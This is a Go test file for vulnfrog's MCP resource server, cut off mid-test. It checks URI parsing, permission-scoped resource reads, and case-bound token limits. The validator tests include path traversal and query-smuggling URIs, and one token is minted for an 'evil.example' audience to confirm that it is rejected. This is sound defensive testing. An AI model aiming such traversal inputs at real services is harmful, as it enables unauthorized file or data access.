package mcp

import (
	"bytes"
	"context"
	"crypto/ecdsa"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"sort"
	"strings"
	"testing"
	"time"

	"github.com/lilfrogdev/vulnfrog/internal/analyzer"
	"github.com/lilfrogdev/vulnfrog/internal/auth"
	"github.com/lilfrogdev/vulnfrog/internal/compliance"
	"github.com/lilfrogdev/vulnfrog/internal/ebpf"
	"github.com/lilfrogdev/vulnfrog/internal/logstore"
	"github.com/lilfrogdev/vulnfrog/internal/models"
	"github.com/lilfrogdev/vulnfrog/internal/proof"
	"github.com/lilfrogdev/vulnfrog/internal/store"
	"github.com/lilfrogdev/vulnfrog/internal/wakeups"
)

func fixtureHash(seed string) []byte {
	sum := sha256.Sum256([]byte(seed))
	out := make([]byte, 32)
	copy(out, sum[:])
	return out
}

func seedCaseResourceFixture(t *testing.T, st store.Store, ws, hostID, caseID, findingID string, category models.FindingCategory) {
	t.Helper()
	seedCasesWithFindings(t, st, ws, hostID, []string{caseID}, map[string][]models.Finding{
		caseID: {{
			ID:          findingID,
			Fingerprint: "fp-" + findingID,
			RuleID:      "rule-" + findingID,
			Category:    category,
			Severity:    models.SeverityHigh,
			Status:      models.FindingStatusOpen,
			Title:       "Finding " + findingID,
			Description: "Evidence for " + findingID,
		}},
	})
}

func seedCasesWithFindings(t *testing.T, st store.Store, workspaceID, hostID string, caseIDs []string, findingsByCase map[string][]models.Finding) {
	t.Helper()
	ctx := context.Background()
	now := time.Now().UTC().Truncate(time.Second)
	if _, err := st.GetHost(ctx, workspaceID, hostID); err != nil {
		host := models.Host{
			ID: hostID, WorkspaceID: workspaceID, Hostname: "host-" + hostID,
			OS: "linux", Distro: "Ubuntu", Status: models.HostStatusOnline,
			Revision: 1, LastHeartbeatAt: now, CreatedAt: now,
		}
		if err := st.UpsertHost(ctx, host); err != nil {
			t.Fatalf("UpsertHost: %v", err)
		}
	}
	normalized := make(map[string][]models.Finding, len(findingsByCase))
	var allFindings []models.Finding
	for _, caseID := range caseIDs {
		findings := findingsByCase[caseID]
		out := make([]models.Finding, 0, len(findings))
		for _, f := range findings {
			if f.WorkspaceID == "" {
				f.WorkspaceID = workspaceID
			}
			if f.HostID == "" {
				f.HostID = hostID
			}
			if f.Fingerprint == "" {
				f.Fingerprint = "fp-" + f.ID
			}
			if f.RuleID == "" {
				f.RuleID = "rule-" + f.ID
			}
			if f.Status == "" {
				f.Status = models.FindingStatusOpen
			}
			if f.Severity == "" {
				f.Severity = models.SeverityHigh
			}
			if f.Title == "" {
				f.Title = "Finding " + f.ID
			}
			if f.Description == "" {
				f.Description = "Finding description"
			}
			if f.FirstSeenAt.IsZero() {
				f.FirstSeenAt = now
			}
			if f.LastSeenAt.IsZero() {
				f.LastSeenAt = now
			}
			out = append(out, f)
			allFindings = append(allFindings, f)
		}
		normalized[caseID] = out
	}
	if len(allFindings) > 0 {
		if _, err := st.ReplaceHostFindings(ctx, workspaceID, hostID, allFindings, now); err != nil {
			t.Fatalf("ReplaceHostFindings: %v", err)
		}
	}
	host, err := st.GetHost(ctx, workspaceID, hostID)
	if err != nil {
		t.Fatalf("GetHost: %v", err)
	}
	state, err := st.GetHostCaseState(ctx, workspaceID, hostID)
	if err != nil {
		t.Fatalf("GetHostCaseState: %v", err)
	}
	nowMs := now.UnixMilli()
	cases := make([]models.Case, 0, len(caseIDs))
	caseFindings := make(map[string][]models.CaseFinding, len(caseIDs))
	for _, caseID := range caseIDs {
		cases = append(cases, models.Case{
			WorkspaceID: workspaceID,
			ID:          caseID,
			HostID:      hostID,
			Hostname:    host.Hostname,
			CaseKey:     fixtureHash("case-key:" + workspaceID + ":" + caseID),
			MemberHash:  fixtureHash("member:" + caseID),
			Kind:        models.CaseKindPackage,
			Target:      models.CaseTarget{Kind: models.CaseKindPackage, PackageName: "openssl"},
			State:       models.CaseStateOpen,
			Severity:    models.SeverityHigh,
			CreatedMs:   nowMs,
			UpdatedMs:   nowMs,
			LastSeenMs:  nowMs,
		})
		refs := make([]models.CaseFinding, 0, len(normalized[caseID]))
		for _, f := range normalized[caseID] {
			refs = append(refs, models.CaseFinding{
				WorkspaceID:  workspaceID,
				CaseID:       caseID,
				FindingID:    f.ID,
				Fingerprint:  f.Fingerprint,
				RuleID:       f.RuleID,
				Category:     f.Category,
				TargetHash:   fixtureHash("target:" + workspaceID + ":" + caseID + ":" + f.ID),
				FirstSeenMs:  nowMs,
				LastSeenMs:   nowMs,
				Active:       true,
				EvidenceHash: fixtureHash("evidence:" + f.ID),
			})
		}
		caseFindings[caseID] = refs
	}
	if err := st.ApplyHostCaseReconciliation(ctx, store.CaseReconcileHostUpdate{
		WorkspaceID:            workspaceID,
		HostID:                 hostID,
		ExpectedCaseGeneration: state.CaseGeneration,
		ExpectedHostRevision:   host.Revision,
		ExpectedSnapshotID:     state.VerificationSnapshotID,
		NowMs:                  nowMs,
		UpsertCases:            cases,
		CaseFindings:           caseFindings,
	}); err != nil {
		t.Fatalf("ApplyHostCaseReconciliation: %v", err)
	}
}

func mintCaseTokenForTest(t *testing.T, st store.Store, a *auth.LocalAdminAuth, workspaceID, caseID, wakeupID, resource, delegatorType, delegatorUserID, delegatorKeyID string) string {
	t.Helper()
	ctx := context.Background()
	w := models.AgentWakeup{
		ID:                wakeupID,
		WorkspaceID:       workspaceID,
		Name:              wakeupID,
		TargetType:        models.WakeupTargetAgentWebhook,
		Enabled:           true,
		MinSeverity:       models.SeverityHigh,
		Events:            []string{models.WakeupEventFindingOpened},
		Config:            map[string]string{"url": "https://agent.example/hook"},
		IncludeMCPToken:   true,
		DelegatedByType:   delegatorType,
		DelegatedByUserID: delegatorUserID,
		DelegatedByKeyID:  delegatorKeyID,
		DelegatedPerms:    models.ReadOnlyPermissions(),
		UpdatedAt:         time.Now().UTC(),
	}
	if err := st.UpsertAgentWakeup(ctx, w); err != nil {
		t.Fatalf("UpsertAgentWakeup: %v", err)
	}
	stored, err := st.GetAgentWakeup(ctx, workspaceID, wakeupID)
	if err != nil {
		t.Fatalf("GetAgentWakeup: %v", err)
	}
	c, err := st.GetCase(ctx, workspaceID, caseID)
	if err != nil {
		t.Fatalf("GetCase: %v", err)
	}
	findings, err := st.ListCaseFindings(ctx, workspaceID, caseID, true)
	if err != nil {
		t.Fatalf("ListCaseFindings: %v", err)
	}
	if len(findings) == 0 {
		t.Fatalf("case %q has no active trigger finding", caseID)
	}
	if resource == "" {
		resource = "https://vulnfrog.test/mcp"
	}
	raw, _, err := a.MintCaseWakeupMCPToken(ctx, workspaceID, *stored, caseID, c.Version, findings[0].FindingID, models.WakeupEventFindingOpened, resource, time.Minute)
	if err != nil {
		t.Fatalf("MintCaseWakeupMCPToken: %v", err)
	}
	return raw
}

func readResourceText(t *testing.T, result map[string]any) string {
	t.Helper()
	contents := asSlice(t, result["contents"])
	if len(contents) != 1 {
		t.Fatalf("contents = %d, want 1", len(contents))
	}
	entry := asMap(t, contents[0])
	text, _ := entry["text"].(string)
	if text == "" {
		t.Fatalf("resource content text is empty: %+v", entry)
	}
	return text
}

func readResourceContent(t *testing.T, result map[string]any) map[string]any {
	t.Helper()
	text := readResourceText(t, result)
	var decoded map[string]any
	if err := json.Unmarshal([]byte(text), &decoded); err != nil {
		t.Fatalf("decode resource content: %v", err)
	}
	return decoded
}

func TestResourceCapabilitiesAndDiscovery(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	seedCaseResourceFixture(t, st, models.DefaultWorkspaceID, "hst_disc", "case_disc", "fnd_disc", models.CategoryExposure)
	token := createKey(t, a, "reader", auth.ScopeRead)

	legacyInit := evResultMap(t, evRequest(t, s, token, "initialize", nil, nil))
	legacyCaps := asMap(t, legacyInit["capabilities"])
	if _, ok := legacyCaps["tools"]; !ok {
		t.Fatalf("legacy capabilities missing tools: %+v", legacyCaps)
	}
	if _, ok := legacyCaps["prompts"]; !ok {
		t.Fatalf("legacy capabilities missing prompts: %+v", legacyCaps)
	}
	legacyResources := asMap(t, legacyCaps["resources"])
	if legacyResources["subscribe"] == true || legacyResources["listChanged"] == true {
		t.Fatalf("legacy resources capability advertised unsupported flags: %+v", legacyResources)
	}

	discover := evResultMap(t, evRequest(t, s, token, "server/discover", nil, evModernHeaders("server/discover", "")))
	dCaps := asMap(t, discover["capabilities"])
	if _, ok := dCaps["resources"]; !ok {
		t.Fatalf("discover capabilities missing resources: %+v", dCaps)
	}
	if _, ok := dCaps["tools"]; !ok {
		t.Fatalf("discover capabilities missing tools: %+v", dCaps)
	}
	if _, ok := dCaps["prompts"]; !ok {
		t.Fatalf("discover capabilities missing prompts: %+v", dCaps)
	}
	if exts := asMap(t, dCaps["extensions"]); exts[eventsExtensionID] == nil {
		t.Fatalf("discover capabilities missing events extension: %+v", dCaps)
	}

	legacyList := evResultMap(t, evRequest(t, s, token, "resources/list", nil, nil))
	for _, key := range []string{"resultType", "ttlMs", "cacheScope"} {
		if _, ok := legacyList[key]; ok {
			t.Fatalf("legacy resources/list included %q: %+v", key, legacyList)
		}
	}
	modernListRec := evRequest(t, s, token, "resources/list", nil, evModernHeaders("resources/list", ""))
	modernList := evResultMap(t, modernListRec)
	if modernList["resultType"] != "complete" || modernList["ttlMs"] != float64(0) || modernList["cacheScope"] != "private" {
		t.Fatalf("modern resources/list metadata = %+v", modernList)
	}

	legacyTemplates := evResultMap(t, evRequest(t, s, token, "resources/templates/list", nil, nil))
	if _, ok := legacyTemplates["resultType"]; ok {
		t.Fatalf("legacy templates/list included resultType: %+v", legacyTemplates)
	}
	modernTemplates := evResultMap(t, evRequest(t, s, token, "resources/templates/list", nil, evModernHeaders("resources/templates/list", "")))
	if modernTemplates["resultType"] != "complete" || modernTemplates["ttlMs"] != float64(0) || modernTemplates["cacheScope"] != "private" {
		t.Fatalf("modern templates/list metadata = %+v", modernTemplates)
	}
	if len(asSlice(t, modernTemplates["resourceTemplates"])) != 5 {
		t.Fatalf("ordinary templates = %d, want 5", len(asSlice(t, modernTemplates["resourceTemplates"])))
	}

	modernRead := evResultMap(t, evRequest(t, s, token, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_disc"},
		evModernHeaders("resources/read", "vulnfrog://cases/case_disc")))
	if modernRead["resultType"] != "complete" {
		t.Fatalf("modern resources/read missing resultType: %+v", modernRead)
	}
	legacyRead := evResultMap(t, evRequest(t, s, token, "resources/read", map[string]any{"uri": "vulnfrog://cases/case_disc"}, nil))
	if _, ok := legacyRead["resultType"]; ok {
		t.Fatalf("legacy resources/read included resultType: %+v", legacyRead)
	}
}

func TestResourceURIParser(t *testing.T) {
	t.Parallel()
	valid := map[string]resourceKind{
		"vulnfrog://cases/case_1":          resourceKindCaseSummary,
		"vulnfrog://cases/case-1/evidence": resourceKindCaseEvidence,
		"vulnfrog://cases/case_1/proofs":   resourceKindCaseProofs,
		"vulnfrog://hosts/host_1/risk":     resourceKindHostRisk,
		"vulnfrog://crypto/cbom":           resourceKindCryptoCBOM,
	}
	for raw, want := range valid {
		ref, rpcErr := parseResourceURI(raw)
		if rpcErr != nil {
			t.Fatalf("parseResourceURI(%q) error: %+v", raw, rpcErr)
		}
		if ref.kind != want || ref.canonical != raw {
			t.Errorf("parseResourceURI(%q) = %+v, want kind %v", raw, ref, want)
		}
	}
	invalid := []string{
		"",
		"http://vulnfrog/cases/case_1",
		"vulnfrog:///cases/case_1",
		"vulnfrog://cases/../case_1",
		"vulnfrog://cases/./case_1",
		"vulnfrog://cases/%2e%2e/case_1",
		"vulnfrog://cases/case_1?workspace=ws",
		"vulnfrog://cases/case_1#fragment",
		"vulnfrog://user@cases/case_1",
		"vulnfrog://cases/",
		"vulnfrog://cases/case_1/",
		"vulnfrog://cases/case_1/evidence/extra",
		"vulnfrog://hosts/host_1",
		"vulnfrog://hosts/host_1/other",
		"vulnfrog://cases/case_1/workspaces/ws_1",
		"vulnfrog://cases/bad id",
		"vulnfrog://cases/" + strings.Repeat("a", maxResourceIDLength+1),
	}
	for _, raw := range invalid {
		if ref, rpcErr := parseResourceURI(raw); rpcErr == nil {
			t.Errorf("parseResourceURI(%q) = %+v, want error", raw, ref)
		} else if rpcErr.Code != -32602 {
			t.Errorf("parseResourceURI(%q) error code = %d, want -32602", raw, rpcErr.Code)
		}
	}

	s, _, a := newTestServer(t)
	token := createKey(t, a, "reader", auth.ScopeRead)
	for _, raw := range []string{"vulnfrog://cases/../x", "vulnfrog://cases/x?y=1", "vulnfrog://cases/x#f"} {
		evExpectError(t, evRequest(t, s, token, "resources/read", map[string]any{"uri": raw}, nil), -32602, "Invalid params: invalid resource URI")
	}
}

func TestResourcesReadPermissionsAndProjection(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	seedCasesWithFindings(t, st, models.DefaultWorkspaceID, "hst_res", []string{"case_res"}, map[string][]models.Finding{
		"case_res": {
			{ID: "fnd_exposure", Category: models.CategoryExposure, RuleID: "rule.exposure"},
			{ID: "fnd_compliance", Category: models.CategoryCompliance, RuleID: "rule.compliance"},
		},
	})

	findingsOnly := createKey(t, a, "findings", models.PermFindingsRead)
	summary := readResourceContent(t, evResultMap(t, evRequest(t, s, findingsOnly, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_res"}, nil)))
	if summary["case_id"] != "case_res" || summary["id"] != "case_res" {
		t.Fatalf("case summary = %+v", summary)
	}
	hostMeta := asMap(t, summary["host"])
	if hostMeta["id"] != "hst_res" {
		t.Fatalf("case summary host = %+v", hostMeta)
	}
	if _, leaked := hostMeta["tags"]; leaked {
		t.Fatalf("findings-only case summary leaked host tags: %+v", hostMeta)
	}

	evidence := readResourceContent(t, evResultMap(t, evRequest(t, s, findingsOnly, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_res/evidence"}, nil)))
	if evidence["evidence_trust"] != "untrusted" {
		t.Fatalf("evidence_trust = %v, want untrusted", evidence["evidence_trust"])
	}
	active := asSlice(t, evidence["active_findings"])
	if len(active) != 1 || asMap(t, active[0])["id"] != "fnd_exposure" {
		t.Fatalf("findings-only active findings = %+v, want only exposure finding", active)
	}

	withCompliance := createKey(t, a, "findings-compliance", models.PermFindingsRead, models.PermComplianceRead)
	evidenceBoth := readResourceContent(t, evResultMap(t, evRequest(t, s, withCompliance, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_res/evidence"}, nil)))
	if active := asSlice(t, evidenceBoth["active_findings"]); len(active) != 2 {
		t.Fatalf("compliance active findings = %d, want 2", len(active))
	}

	hostsFindings := createKey(t, a, "hosts-findings", models.PermHostsRead, models.PermFindingsRead)
	risk := readResourceContent(t, evResultMap(t, evRequest(t, s, hostsFindings, "resources/read",
		map[string]any{"uri": "vulnfrog://hosts/hst_res/risk"}, nil)))
	if risk["host_id"] != "hst_res" || risk["resource_uri"] != "vulnfrog://hosts/hst_res/risk" {
		t.Fatalf("host risk resource = %+v", risk)
	}
	if _, ok := risk["attack_paths"]; !ok {
		t.Fatalf("host risk resource missing attack_paths: %+v", risk)
	}
	hostsOnly := createKey(t, a, "hosts-only", models.PermHostsRead)
	evExpectError(t, evRequest(t, s, hostsOnly, "resources/read",
		map[string]any{"uri": "vulnfrog://hosts/hst_res/risk"}, nil), errCodeForbidden, "Forbidden: missing permission findings:read")

	noExport := createKey(t, a, "compliance-read", models.PermComplianceRead)
	evExpectError(t, evRequest(t, s, noExport, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_res/proofs"}, nil), errCodeForbidden, "Forbidden: missing permission compliance:export")
	exporter := createKey(t, a, "exporter", models.PermComplianceExport)
	evExpectError(t, evRequest(t, s, exporter, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_res/proofs"}, nil), errCodeForbidden, "Forbidden: missing permission findings:read")
	proofsReader := createKey(t, a, "proofs-reader", models.PermComplianceExport, models.PermFindingsRead)
	proofs := readResourceContent(t, evResultMap(t, evRequest(t, s, proofsReader, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_res/proofs", "detail": "full"}, nil)))
	if proofs["case_id"] != "case_res" {
		t.Fatalf("proofs resource = %+v", proofs)
	}
	if _, ok := proofs["proofs"]; !ok {
		t.Fatalf("proofs resource missing proofs array: %+v", proofs)
	}
	if _, ok := proofs["envelopes"]; !ok {
		t.Fatalf("proofs resource missing envelopes array: %+v", proofs)
	}

	evExpectError(t, evRequest(t, s, exporter, "resources/read",
		map[string]any{"uri": "vulnfrog://crypto/cbom"}, nil), errCodeForbidden, "Forbidden: missing permission hosts:read")
	cryptoToken := createKey(t, a, "crypto", models.PermComplianceExport, models.PermHostsRead)
	cbomResult := evResultMap(t, evRequest(t, s, cryptoToken, "resources/read",
		map[string]any{"uri": "vulnfrog://crypto/cbom"}, nil))
	contents := asSlice(t, cbomResult["contents"])
	if len(contents) != 1 || asMap(t, contents[0])["mimeType"] != compliance.CBOMMediaType {
		t.Fatalf("cbom contents = %+v, want mimeType %s", contents, compliance.CBOMMediaType)
	}
	cbom := readResourceContent(t, cbomResult)
	if cbom["bomFormat"] != "CycloneDX" || cbom["specVersion"] != "1.6" {
		t.Fatalf("cbom resource format = %v/%v, want CycloneDX/1.6", cbom["bomFormat"], cbom["specVersion"])
	}
	if _, ok := cbom["components"]; !ok {
		t.Fatalf("cbom resource missing components: %+v", cbom)
	}
}

func TestCaseBoundTokenResourceSecurity(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	seedCasesWithFindings(t, st, models.DefaultWorkspaceID, "hst_case", []string{"case_a", "case_b"}, map[string][]models.Finding{
		"case_a": {{ID: "fnd_a", Category: models.CategoryExposure}},
		"case_b": {{ID: "fnd_b", Category: models.CategoryExposure}},
	})
	token := mintCaseTokenForTest(t, st, a, models.DefaultWorkspaceID, "case_a", "wkp_case_a", "", models.WakeupDelegatorDeclarative, "", "")

	legacyInit := evResultMap(t, evRequest(t, s, token, "initialize", nil, nil))
	legacyCaps := asMap(t, legacyInit["capabilities"])
	if len(legacyCaps) != 1 {
		t.Fatalf("case token legacy capabilities = %+v, want only resources", legacyCaps)
	}
	if _, ok := legacyCaps["tools"]; ok {
		t.Fatalf("case token legacy capabilities leaked tools: %+v", legacyCaps)
	}
	if _, ok := legacyCaps["prompts"]; ok {
		t.Fatalf("case token legacy capabilities leaked prompts: %+v", legacyCaps)
	}
	if _, ok := legacyCaps["extensions"]; ok {
		t.Fatalf("case token legacy capabilities leaked extensions: %+v", legacyCaps)
	}
	if _, ok := asMap(t, legacyCaps["resources"])["subscribe"].(bool); !ok {
		t.Fatalf("case token legacy resources capability missing subscribe=false: %+v", legacyCaps)
	}
	if _, rpcErr := decodeResultErr(evRequest(t, s, token, "ping", nil, nil)); rpcErr != nil {
		t.Fatalf("case token legacy ping error: %+v", rpcErr)
	}

	discover := evResultMap(t, evRequest(t, s, token, "server/discover", nil, evModernHeaders("server/discover", "")))
	dCaps := asMap(t, discover["capabilities"])
	if len(dCaps) != 1 {
		t.Fatalf("case token discover capabilities = %+v, want only resources", dCaps)
	}
	if _, ok := dCaps["resources"]; !ok {
		t.Fatalf("case token discover missing resources: %+v", dCaps)
	}
	if _, ok := dCaps["tools"]; ok {
		t.Fatalf("case token discover leaked tools: %+v", dCaps)
	}
	if _, ok := dCaps["extensions"]; ok {
		t.Fatalf("case token discover leaked extensions: %+v", dCaps)
	}

	list := evResultMap(t, evRequest(t, s, token, "resources/list", nil, nil))
	resources := asSlice(t, list["resources"])
	if len(resources) != 2 {
		t.Fatalf("case token resources = %d, want 2", len(resources))
	}
	gotURIs := []string{asMap(t, resources[0])["uri"].(string), asMap(t, resources[1])["uri"].(string)}
	wantURIs := []string{"vulnfrog://cases/case_a", "vulnfrog://cases/case_a/evidence"}
	for i := range wantURIs {
		if gotURIs[i] != wantURIs[i] {
			t.Fatalf("case token resources = %v, want %v", gotURIs, wantURIs)
		}
	}
	rawList, _ := json.Marshal(list)
	if strings.Contains(string(rawList), "case_b") || strings.Contains(string(rawList), "other_workspaces") {
		t.Fatalf("case token resources/list leaked other cases or workspaces: %s", rawList)
	}

	templates := evResultMap(t, evRequest(t, s, token, "resources/templates/list", nil, nil))
	templateList := asSlice(t, templates["resourceTemplates"])
	if len(templateList) != 2 {
		t.Fatalf("case token templates = %d, want 2", len(templateList))
	}
	for _, raw := range templateList {
		tpl := asMap(t, raw)
		uri, _ := tpl["uriTemplate"].(string)
		if uri != "vulnfrog://cases/{case_id}" && uri != "vulnfrog://cases/{case_id}/evidence" {
			t.Fatalf("case token template leaked %q", uri)
		}
	}

	summary := readResourceContent(t, evResultMap(t, evRequest(t, s, token, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_a"},
		evModernHeaders("resources/read", "vulnfrog://cases/case_a"))))
	if summary["case_id"] != "case_a" {
		t.Fatalf("case token summary = %+v", summary)
	}
	evidence := readResourceContent(t, evResultMap(t, evRequest(t, s, token, "resources/read",
		map[string]any{"uri": "vulnfrog://cases/case_a/evidence"}, nil)))
	if evidence["evidence_trust"] != "untrusted" {
		t.Fatalf("case token evidence_trust = %v", evidence["evidence_trust"])
	}
	if active := asSlice(t, evidence["active_findings"]); len(active) != 1 || asMap(t, active[0])["id"] != "fnd_a" {
		t.Fatalf("case token active findings = %+v", active)
	}

	for _, uri := range []string{
		"vulnfrog://cases/case_a/proofs",
		"vulnfrog://cases/case_b",
		"vulnfrog://cases/case_b/evidence",
		"vulnfrog://hosts/hst_case/risk",
		"vulnfrog://crypto/cbom",
	} {
		evExpectError(t, evRequest(t, s, token, "resources/read", map[string]any{"uri": uri}, nil),
			errCodeForbidden, caseTokenForbiddenMessage)
	}

	for _, tc := range []struct {
		method  string
		params  any
		headers map[string]string
	}{
		{"events/stream", map[string]any{"name": store.SignalKindRuntimeDetected}, evModernHeaders("events/stream", store.SignalKindRuntimeDetected)},
		{"events/poll", map[string]any{"name": store.SignalKindRuntimeDetected}, evModernHeaders("events/poll", store.SignalKindRuntimeDetected)},
		{"events/list", nil, evModernHeaders("events/list", "")},
		{"tools/list", nil, nil},
		{"tools/call", map[string]any{"name": "list_hosts", "arguments": map[string]any{}}, nil},
		{"prompts/list", nil, nil},
		{"custom/unknown", nil, nil},
		{"initialize", nil, evModernHeaders("initialize", "")},
		{"ping", nil, evModernHeaders("ping", "")},
	} {
		rec := evRequest(t, s, token, tc.method, tc.params, tc.headers)
		evExpectError(t, rec, errCodeForbidden, caseTokenForbiddenMessage)
		if tc.method == "events/stream" && strings.HasPrefix(rec.Header().Get("Content-Type"), "text/event-stream") {
			t.Fatalf("events/stream was not rejected pre-dispatch for case token")
		}
	}

	for _, method := range []string{http.MethodDelete, http.MethodGet} {
		req := httptest.NewRequest(method, "/mcp", nil)
		req.Header.Set("Authorization", "Bearer "+token)
		rec := httptest.NewRecorder()
		s.ServeHTTP(rec, req)
		if rec.Code != http.StatusForbidden && rec.Code != http.StatusMethodNotAllowed {
			t.Fatalf("%s with case token status = %d, want 403/405 (body %s)", method, rec.Code, rec.Body.String())
		}
	}

	wsReq := evBuildRequest(t, token, "resources/list", nil, nil, nil)
	wsReq.Header.Set("X-Workspace-ID", models.DefaultWorkspaceID)
	wsRec := httptest.NewRecorder()
	s.ServeHTTP(wsRec, wsReq)
	if wsRec.Code != http.StatusForbidden {
		t.Fatalf("X-Workspace-ID with case token status = %d, want 403", wsRec.Code)
	}
	queryReq := httptest.NewRequest(http.MethodPost, "/mcp?workspace=ws_other", bytes.NewReader([]byte(`{"jsonrpc":"2.0","id":1,"method":"resources/list"}`)))
	queryReq.Header.Set("Authorization", "Bearer "+token)
	queryReq.Header.Set("Content-Type", "application/json")
	queryRec := httptest.NewRecorder()
	s.ServeHTTP(queryRec, queryReq)
	if queryRec.Code != http.StatusForbidden {
		t.Fatalf("?workspace= with case token status = %d, want 403", queryRec.Code)
	}

	badResourceToken := mintCaseTokenForTest(t, st, a, models.DefaultWorkspaceID, "case_a", "wkp_case_bad", "https://evil.example/mcp", models.WakeupDelegatorDeclarative, "", "")
	evExpectError(t, evRequest(t, s, badResourceToken, "resources/list", nil, nil), errCodeForbidden, caseTokenForbiddenMessage)
	endpointToken := mintCaseTokenForTest(t, st, a, models.DefaultWorkspaceID, "case_a", "wkp_case_endpoint", "https://vulnfrog.test/mcp", models.WakeupDelegatorDeclarative, "", "")
	if _, rpcErr := decodeResultErr(evRequest(t, s, endpointToken, "resources/list", nil, nil)); rpcErr != nil {
		t.Fatalf("canonical endpoint resource token rejected: %+v", rpcErr)
	}

	c, err := st.GetCase(context.Background(), models.DefaultWorkspaceID, "case_a")
	if err != nil {
		t.Fatalf("GetCase: %v", err)
	}
	if _, err := st.ResolveCaseManual(context.Background(), store.CaseLifecycleTransitionParams{
		WorkspaceID:         models.DefaultWorkspaceID,
		CaseID:              "case_a",
		ExpectedCaseVersion: c.Version,
		Actor:               "usr_test",
		ResolutionKind:      models.CaseResolutionManual,
		Reason:              "closed for test",
	}); err != nil {
		t.Fatalf("ResolveCaseManual: %v", err)
	}
	closedRec := evRequest(t, s, token, "resources/list", nil, nil)
	if closedRec.Code != http.StatusUnauthorized {
		t.Fatalf("closed case token status = %d, want 401 body %s", closedRec.Code, closedRec.Body.String())
	}
}

func TestCaseBoundTokenHostProjectionRestricted(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	seedCasesWithFindings(t, st, models.DefaultWorkspaceID, "hst_bound", []string{"case_bound"}, map[string][]models.Finding{
		"case_bound": {{ID: "fnd_bound", Category: models.CategoryExposure}},
	})
	ctx := context.Background()
	host, err := st.GetHost(ctx, models.DefaultWorkspaceID, "hst_bound")
	if err != nil {
		t.Fatalf("GetHost: %v", err)
	}
	host.Tags = map[string]string{"env": "prod"}
	host.PostureScore = 42
	host.FindingCounts = models.SeverityCounts{Critical: 1}
	host.IPs = []string{"10.0.0.1"}
	if err := st.UpsertHost(ctx, *host); err != nil {
		t.Fatalf("UpsertHost: %v", err)
	}
	token := mintCaseTokenForTest(t, st, a, models.DefaultWorkspaceID, "case_bound", "wkp_bound", "", models.WakeupDelegatorDeclarative, "", "")

	forbidden := map[string]bool{
		"tags":                     true,
		"posture_score":            true,
		"finding_counts":           true,
		"ips":                      true,
		"host_state":               true,
		"evidence_epoch":           true,
		"verification_snapshot_id": true,
	}
	for _, uri := range []string{"vulnfrog://cases/case_bound", "vulnfrog://cases/case_bound/evidence"} {
		for _, detail := range []string{"summary", "full"} {
			result := evResultMap(t, evRequest(t, s, token, "resources/read", map[string]any{"uri": uri, "detail": detail}, nil))
			content := readResourceContent(t, result)
			assertNoForbiddenResourceKeys(t, content, forbidden, uri+"/"+detail)
			if content["case_id"] != "case_bound" {
				t.Fatalf("%s/%s case_id = %v", uri, detail, content["case_id"])
			}
		}
	}
}

func assertNoForbiddenResourceKeys(t *testing.T, value any, forbidden map[string]bool, path string) {
	t.Helper()
	switch v := value.(type) {
	case map[string]any:
		for key, child := range v {
			if forbidden[key] {
				t.Fatalf("%s leaked forbidden key %q", path, key)
			}
			assertNoForbiddenResourceKeys(t, child, forbidden, path+"."+key)
		}
	case []any:
		for i, child := range v {
			assertNoForbiddenResourceKeys(t, child, forbidden, fmt.Sprintf("%s[%d]", path, i))
		}
	}
}

func decodeResultErr(rec *httptest.ResponseRecorder) (map[string]any, *evError) {
	var env evEnvelope
	if err := json.Unmarshal(rec.Body.Bytes(), &env); err != nil {
		return nil, &evError{Code: -32700, Message: err.Error()}
	}
	if env.Error != nil {
		return nil, env.Error
	}
	var out map[string]any
	if err := json.Unmarshal(env.Result, &out); err != nil {
		return nil, &evError{Code: -32603, Message: err.Error()}
	}
	return out, nil
}

func TestCaseBoundTokenRevokedOnDelegatorRevocation(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	seedCaseResourceFixture(t, st, models.DefaultWorkspaceID, "hst_revoke", "case_revoke", "fnd_revoke", models.CategoryExposure)
	rawKey := createKey(t, a, "delegator-key", append([]string{models.PermAlertsWrite}, models.ReadOnlyPermissions()...)...)
	key, err := st.GetAPIKeyByHash(context.Background(), a.HashToken(rawKey))
	if err != nil {
		t.Fatalf("GetAPIKeyByHash: %v", err)
	}
	token := mintCaseTokenForTest(t, st, a, models.DefaultWorkspaceID, "case_revoke", "wkp_revoke", "", models.WakeupDelegatorAPIKey, "", key.ID)
	if rec := evRequest(t, s, token, "resources/list", nil, nil); rec.Code != http.StatusOK {
		t.Fatalf("active delegator case token status = %d, body %s", rec.Code, rec.Body.String())
	}
	if err := st.DeleteAPIKey(context.Background(), models.DefaultWorkspaceID, key.ID); err != nil {
		t.Fatalf("DeleteAPIKey: %v", err)
	}
	rec := evRequest(t, s, token, "resources/list", nil, nil)
	if rec.Code != http.StatusUnauthorized {
		t.Fatalf("revoked delegator case token status = %d, want 401 body %s", rec.Code, rec.Body.String())
	}
}

func TestResourceListPaginationAndCursorBinding(t *testing.T) {
	t.Parallel()
	s, st, a := newTestServer(t)
	caseIDs := make([]string, 0, 120)
	findings := make(map[string][]models.Finding, 120)
	for i := 0; i < 120; i++ {
		id := "case_page_" + string(rune('a'+i/26)) + string(rune('a'+i%26))
		caseIDs = append(caseIDs, id)
		findings[id] = []models.Finding{{ID: id + "_finding", Category: models.CategoryExposure}}
	}
	seedCasesWithFindings(t, st, models.DefaultWorkspaceID, "hst_page", caseIDs, findings)
	// Store uses one finding per case id; our helper replaces per host, so ensure each case ref matches.
	tokenA := createKey(t, a, "pager-a", models.PermFindingsRead)
	tokenB := createKey(t, a, "pager-b", models.PermFindingsRead)

	first := evResultMap(t, evRequest(t, s, tokenA, "resources/list", nil, nil))
	pageA := asSlice(t, first["resources"])
	if len(pageA) != defaultResourcePageSize {
		t.Fatalf("first page resources = %d, want %d", len(pageA), defaultResourcePageSize)
	}
